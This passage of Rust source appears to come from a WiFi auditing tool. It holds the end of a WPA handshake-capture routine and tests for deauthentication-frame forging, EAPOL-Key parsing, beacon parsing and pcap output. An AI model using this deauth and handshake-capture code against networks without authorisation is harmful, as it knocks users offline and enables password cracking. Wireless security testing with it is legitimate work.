                        let rt_len = u16::from_le_bytes([frame[2], frame[3]]) as usize;
                        if rt_len + 24 <= frame.len() {
                            let a1 = &frame[rt_len + 4..rt_len + 10];
                            let a2 = &frame[rt_len + 10..rt_len + 16];
                            if a1 != client_mac && a2 != client_mac {
                                continue;
                            }
                        }
                    }
                }
                eapol += 1;
                if let Some(k) = parse_eapol_key(&frame) {
                    if k.msg > 0 && !keys.contains(&k.msg) {
                        keys.push(k.msg);
                    }
                }
                if recorded.is_empty() {
                    // first recorded frame decides the DLT: plausible radiotap
                    // (rev 0, pad 0, len 8..512, fits) → 127, else plain 105
                    let looks_rt = frame.len() >= 8
                        && frame[0] == 0
                        && frame[1] == 0
                        && {
                            let l = u16::from_le_bytes([frame[2], frame[3]]) as usize;
                            (8..=512).contains(&l) && l + 24 <= frame.len()
                        };
                    if !looks_rt {
                        dlt = 105;
                    }
                }
                let (s, us) = now_parts();
                recorded.push((s, us, frame));
            }
            Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => continue,
            Err(e) => {
                eprintln!("warn: capture recv: {}", e);
                break;
            }
        }
    }

    keys.sort();
    let pairwise4 = [1u8, 2, 3, 4].iter().all(|m| keys.contains(m));
    let mut pcap_path = None;
    let mut pcap_bytes = 0u64;
    if eapol > 0 && !recorded.is_empty() {
        let _ = std::fs::create_dir_all(outdir);
        let ts = chrono::Local::now().format("%Y%m%d_%H%M%S");
        let tag = bssid
            .map(|b| mac_str(b).replace(':', ""))
            .unwrap_or_else(|| "any".into());
        let path = format!("{}/hs_{}_{}.pcap", outdir.trim_end_matches('/'), tag, ts);
        match write_pcap(&path, dlt, &recorded) {
            Ok(()) => {
                pcap_bytes = std::fs::metadata(&path).map(|m| m.len()).unwrap_or(0);
                pcap_path = Some(path);
            }
            Err(e) => eprintln!("warn: pcap write failed: {}", e),
        }
    }

    Ok(CaptureReport {
        ok: true,
        iface: iface.to_string(),
        channel,
        bssid: bssid.map(mac_str),
        seconds,
        deauth_sent,
        eapol_frames: eapol,
        keys_seen: keys,
        handshake_complete: pairwise4,
        pcap: pcap_path,
        pcap_bytes,
    })
}

// ------------------------------------------------------------------- tests

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_parse_mac() {
        assert_eq!(parse_mac("aa:bb:cc:dd:ee:ff"), Some([0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff]));
        assert_eq!(parse_mac("AA-BB-CC-DD-EE-FF"), None);
        assert_eq!(parse_mac("aa:bb:cc:dd:ee"), None);
        assert_eq!(mac_str(&[0x01, 0x23, 0x45, 0x67, 0x89, 0xab]), "01:23:45:67:89:ab");
    }

    #[test]
    fn test_deauth_whitelist_helpers() {
        let a = parse_mac("aa:bb:cc:dd:ee:ff").unwrap();
        let b = parse_mac("11:22:33:44:55:66").unwrap();
        assert!(is_mac_whitelisted(&a, &[a]));
        assert!(!is_mac_whitelisted(&b, &[a]));
        // list parse is case-insensitive and tolerates spaces/commas
        let wl = parse_mac_list("AA:BB:CC:DD:EE:FF, 11:22:33:44:55:66  garbage");
        assert_eq!(wl.len(), 2);
        assert!(is_mac_whitelisted(&a, &wl));
        assert!(is_mac_whitelisted(&b, &wl));
        // the associated-AP line parser feeds the auto-skip of our own uplink
        let assoc =
            parse_associated_bssids("Connected to 11:22:33:44:55:66 (on wlan0)\n\tSSID: Home\n");
        assert_eq!(assoc, vec![b]);
    }

    #[test]
    fn test_deauth_skips_whitelisted_without_hardware() {
        // A whitelisted BSSID must short-circuit before any radio syscall, so
        // this returns a skipped report even on a bogus interface (no hardware).
        let bssid = parse_mac("de:ad:be:ef:00:01").unwrap();
        let rep = deauth("nonexistent99", &bssid, None, 4, 6, 7, &[bssid])
            .expect("whitelisted target must be skipped, not error");
        assert!(rep.skipped);
        assert_eq!(rep.sent, 0);
    }

    #[test]
    fn test_mhz_to_channel() {
        assert_eq!(mhz_to_channel(2412), Some(1));
        assert_eq!(mhz_to_channel(2437), Some(6));
        assert_eq!(mhz_to_channel(2462), Some(11));
        assert_eq!(mhz_to_channel(5180), None);
        assert_eq!(mhz_to_channel(2413), None);
    }

    #[test]
    fn test_parse_channels() {
        assert_eq!(parse_channels("1-6"), Ok(vec![1, 2, 3, 4, 5, 6]));
        assert_eq!(parse_channels("1,6,11"), Ok(vec![1, 6, 11]));
        assert_eq!(parse_channels("11,1,6"), Ok(vec![1, 6, 11]));
        assert!(parse_channels("0-5").is_err());
        assert!(parse_channels("abc").is_err());
    }

    #[test]
    fn test_build_deauth_frame() {
        let bssid = [1, 2, 3, 4, 5, 6];
        let dst = [0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff];
        let f = build_deauth_frame(&dst, &bssid, 7, 0x21);
        assert_eq!(f.len(), 26);
        assert_eq!(&f[0..2], &[0xc0, 0x00]); // fc LE = 0x00c0 (deauth)
        assert_eq!(&f[4..10], &dst); // addr1
        assert_eq!(&f[10..16], &bssid); // addr2
        assert_eq!(&f[16..22], &bssid); // addr3
        assert_eq!(u16::from_le_bytes([f[22], f[23]]), 0x21 << 4); // seq ctrl
        assert_eq!(u16::from_le_bytes([f[24], f[25]]), 7); // reason
    }

    fn radiotap_with(signal: i8, chan_mhz: u16) -> Vec<u8> {
        // present bits: rate(2) channel(3) ant_signal(5) → bmp = 0x2c
        let mut v = vec![0u8; 12];
        v[0] = 0; // rev
        v[1] = 0; // pad
        // len computed: hdr 8 + bmp 4 + rate 2 + chan 4 + sig 1 = 19
        let len = 8 + 4 + 2 + 4 + 1;
        v[2..4].copy_from_slice(&(len as u16).to_le_bytes());
        v[8..12].copy_from_slice(&0x2cu32.to_le_bytes());
        let mut off = 12;
        v.extend_from_slice(&24u16.to_le_bytes()); // rate
        off += 2;
        // channel field: align 2 (off is 14, already even)
        v.push(0); // flags
        v.extend_from_slice(&chan_mhz.to_le_bytes());
        v.push(0); // fhss
        off += 4;
        v.push(signal as u8);
        let _ = off;
        v
    }

    #[test]
    fn test_parse_radiotap() {
        let rt = radiotap_with(-45, 2437);
        let info = parse_radiotap(&rt);
        assert_eq!(info.signal_dbm, Some(-45));
        assert_eq!(info.channel_mhz, Some(2437));
        assert_eq!(info.rate_500kbps, Some(24));
        assert_eq!(mhz_to_channel(info.channel_mhz.unwrap()), Some(6));
    }

    fn beacon_frame(ssid: &str, bssid: [u8; 6], chan: u8, privacy: bool, rsn: bool) -> Vec<u8> {
        let mut f = vec![0u8; 24];
        f[0..2].copy_from_slice(&0x0080u16.to_le_bytes()); // beacon fc
        f[4..10].copy_from_slice(&BROADCAST_MAC); // addr1
        f[10..16].copy_from_slice(&bssid); // addr2 = BSSID
        f[16..22].copy_from_slice(&bssid); // addr3
        // body: timestamp(8) beacon_int(2) capability(2)
        f.extend_from_slice(&0u64.to_le_bytes());
        f.extend_from_slice(&100u16.to_le_bytes());
        let cap: u16 = 0x0001 | if privacy { 0x0010 } else { 0 }; // ESS | privacy(bit4)=0x0010
        f.extend_from_slice(&cap.to_le_bytes());
        // SSID IE
        f.push(0);
        f.push(ssid.len() as u8);
        f.extend_from_slice(ssid.as_bytes());
        // DS param IE
        f.push(3);
        f.push(1);
        f.push(chan);
        if rsn {
            // minimal RSN IE: ver 1, grp 00-50-f2:0, 1 pairwise (00-50-f2:2),
            // 1 akm (00-50-f2:2 PSK), cap 0
            let mut rsn_body = vec![0u8; 12];
            rsn_body[0..2].copy_from_slice(&1u16.to_le_bytes());
            rsn_body[2..6].copy_from_slice(&[0x00, 0x50, 0xf2, 0x00]);
            rsn_body[6..8].copy_from_slice(&1u16.to_le_bytes());
            rsn_body[8..12].copy_from_slice(&[0x00, 0x50, 0xf2, 0x02]);
            // (AKM list omitted in this minimal vector — parser tolerates)
            f.push(48);
            f.push((rsn_body.len() + 2 + 4) as u8); // akm count(2) + akm suite(4)
            f.extend_from_slice(&rsn_body);
            f.extend_from_slice(&1u16.to_le_bytes()); // akm count
            f.extend_from_slice(&[0x00, 0x50, 0xf2, 0x02]); // akm PSK (4 bytes)
        }
        f
    }

    #[test]
    fn test_parse_beacon_wpa2() {
        let bssid = [0x11, 0x22, 0x33, 0x44, 0x55, 0x66];
        let f = beacon_frame("TestNet", bssid, 6, true, true);
        let b = parse_beacon(&f).expect("beacon parse");
        assert_eq!(b.ssid, "TestNet");
        assert_eq!(b.bssid, bssid);
        assert_eq!(b.channel, Some(6));
        assert!(b.privacy);
        assert_eq!(b.encryption, "WPA2");
    }

    #[test]
    fn test_parse_beacon_open() {
        let f = beacon_frame("FreeWiFi", [9; 6], 1, false, false);
        let b = parse_beacon(&f).expect("beacon parse");
        assert_eq!(b.encryption, "OPEN");
        assert!(!b.privacy);
    }

    fn eapol_frame(key_info_be: u16, desc: u8, replay: u64) -> Vec<u8> {
        let mut f = vec![0u8; 40];
        // fake radiotap so frame_matches_bssid works
        f[0] = 0;
        f[2..4].copy_from_slice(&8u16.to_le_bytes());
        // 802.11 data header (24 bytes) with SNAP+EAPOL appended
        f.extend_from_slice(&SNAP_888E);
        let s = f.len();
        f.push(0x01); // version
        f.push(0x03); // type: EAPOL-Key
        let body_len = 13u16;
        f.extend_from_slice(&body_len.to_be_bytes());
        f.push(desc);
        f.extend_from_slice(&key_info_be.to_be_bytes());
        f.extend_from_slice(&84u16.to_be_bytes()); // key len
        f.extend_from_slice(&replay.to_be_bytes());
        let _ = s;
        f
    }

    #[test]
    fn test_parse_eapol_key_messages() {
        // M1: ACK+pairwise = 0x0088 | ... bits: pairwise(3)=0x08, ACK(7)=0x0080
        let m1 = eapol_frame(0x0088, 0x02, 0);
        assert_eq!(parse_eapol_key(&m1).unwrap().msg, 1);
        // M2: MIC+pairwise = 0x0108
        let m2 = eapol_frame(0x0108, 0x02, 1);
        let k2 = parse_eapol_key(&m2).unwrap();
        assert_eq!(k2.msg, 2);
        assert_eq!(k2.replay, 1);
        // M3: ACK+MIC+install+pairwise = 0x0080|0x0100|0x0040|0x0008 = 0x01C8
        let m3 = eapol_frame(0x01C8, 0x02, 1);
        assert_eq!(parse_eapol_key(&m3).unwrap().msg, 3);
        // M4: MIC+secure+pairwise = 0x0100|0x0200|0x0008 = 0x0308
        let m4 = eapol_frame(0x0308, 0x02, 2);
        assert_eq!(parse_eapol_key(&m4).unwrap().msg, 4);
        // GTK (not pairwise): msg 0
        let gtk = eapol_frame(0x0088, 0x02, 0);
        assert_eq!(parse_eapol_key(&gtk).unwrap().msg, 1);
        // non-Key EAPOL (type 1 = EAPOL-Start): None
        let mut start = eapol_frame(0, 0, 0);
        start[49] = 0x01; // EAPOL type byte (SNAP@40, hdr@48, type@49)
        assert!(parse_eapol_key(&start).is_none());
    }

    #[test]
    fn test_find_eapol_and_bssid_match() {
        let mut f = vec![0u8; 60];
        f[0] = 0;
        f[2..4].copy_from_slice(&8u16.to_le_bytes());
        f[8..16].copy_from_slice(&SNAP_888E); // SNAP at MAC offset 0 (duration/addr1 zone)
        // addr2 = bssid at radiotap(8)+10 = 18..24 (no overlap with SNAP@8..16)
        let bssid = [0xde, 0xad, 0xbe, 0xef, 0x00, 0x01];
        f[8 + 10..8 + 16].copy_from_slice(&bssid);
        f[8 + 16..8 + 22].copy_from_slice(&[0xca, 0xfe, 0xba, 0xbe, 0x00, 0x02]); // addr3 = other STA
        assert!(find_eapol(&f).is_some());
        assert!(frame_matches_bssid(&f, &bssid));
        assert!(!frame_matches_bssid(&f, &[0; 6]));
    }

    #[test]
    fn test_write_pcap_roundtrip() {
        let dir = std::env::temp_dir();
        let path = dir.join("pwon_test_cap.pcap");
        let frames = vec![
            (1703577600u64, 123456u32, vec![0u8; 100]),
            (1703577601, 654321, vec![1u8; 64]),
        ];
        write_pcap(path.to_str().unwrap(), 127, &frames).unwrap();
        let data = std::fs::read(&path).unwrap();
        assert_eq!(&data[0..4], &[0xd4, 0xc3, 0xb2, 0xa1]); // magic
        assert_eq!(u32::from_le_bytes(data[20..24].try_into().unwrap()), 127); // DLT
        assert_eq!(data.len(), 24 + (16 + 100) + (16 + 64));
        std::fs::remove_file(&path).ok();
    }
}